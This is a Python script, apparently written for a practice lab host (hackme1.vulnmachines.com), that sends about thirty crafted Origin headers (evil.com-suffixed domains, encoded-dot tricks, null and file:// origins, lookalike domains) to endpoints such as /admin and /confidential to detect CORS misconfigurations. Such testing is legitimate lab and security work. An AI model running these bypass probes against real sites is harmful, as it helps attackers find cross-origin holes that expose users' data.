#!/usr/bin/env python3
import requests
import sys

base_url = "http://hackme1.vulnmachines.com:9500"

# Técnicas de bypass de regex comunes para CORS
bypass_origins = [
    # Bypass básicos
    "https://hackme1.vulnmachines.com",
    "http://hackme1.vulnmachines.com", 
    "https://hackme1.vulnmachines.com.evil.com",
    "https://evil.hackme1.vulnmachines.com",
    "https://hackme1vulnmachines.com",
    
    # Bypass con subdominios
    "https://sub.hackme1.vulnmachines.com",
    "https://api.hackme1.vulnmachines.com",
    "https://admin.hackme1.vulnmachines.com",
    
    # Bypass con puertos
    "https://hackme1.vulnmachines.com:8080",
    "https://hackme1.vulnmachines.com:443",
    "https://hackme1.vulnmachines.com:9500",
    
    # Bypass con caracteres especiales
    "https://hackme1.vulnmachines.com%2eevil.com",
    "https://hackme1.vulnmachines.com%252eevil.com",
    "https://hackme1.vulnmachines.com\\.evil.com",
    "https://hackme1.vulnmachines.com..evil.com",
    
    # Bypass con null origin
    "null",
    
    # Bypass con file protocol
    "file://",
    
    # Bypass con diferentes dominios similares
    "https://hackme1vulnmachines.com",
    "https://hackme1-vulnmachines.com",
    "https://hackme1_vulnmachines.com",
    
    # Bypass con otros TLD
    "https://hackme1.vulnmachines.net",
    "https://hackme1.vulnmachines.org",
    
    # Bypass con paths
    "https://hackme1.vulnmachines.com/evil",
    
    # Bypass con unicode
    "https://hackme1.vulnmachines.com",
    
    # Sin protocolo
    "hackme1.vulnmachines.com",
    
    # Con diferentes esquemas
    "ftp://hackme1.vulnmachines.com",
    "data://hackme1.vulnmachines.com",
]

# Endpoints principales para probar
endpoints = ["/", "/api", "/confidential", "/login", "/admin", "/secure"]

print("Testing CORS Regex Bypass techniques...")
print("=" * 60)

for endpoint in endpoints:
    print(f"\n[*] Testing endpoint: {endpoint}")
    
    for origin in bypass_origins:
        try:
            url = base_url + endpoint
            headers = {"Origin": origin}
            
            response = requests.get(url, headers=headers, timeout=5)
            cors_header = response.headers.get('Access-Control-Allow-Origin', '')
            
            # Buscar comportamientos diferentes
            if cors_header and cors_header != origin and cors_header != "*":
                print(f"  [!] DIFFERENT BEHAVIOR - Origin: {origin}")
                print(f"      Response CORS: {cors_header}")
                print(f"      Status: {response.status_code}")
                
            elif cors_header == "*" and origin in ["null", "file://"]:
                print(f"  [+] POTENTIAL BYPASS - Origin: {origin}")
                print(f"      Response CORS: {cors_header}")
                
            elif not cors_header and response.status_code == 200:
                print(f"  [!] NO CORS HEADER - Origin: {origin}")
                print(f"      Status: {response.status_code}")
                
            elif response.status_code not in [200, 400, 404, 500]:
                print(f"  [!] UNUSUAL STATUS - Origin: {origin}")
                print(f"      Status: {response.status_code}")
                print(f"      CORS: {cors_header}")
                
        except Exception as e:
            continue

print("\nRegex bypass testing completed!")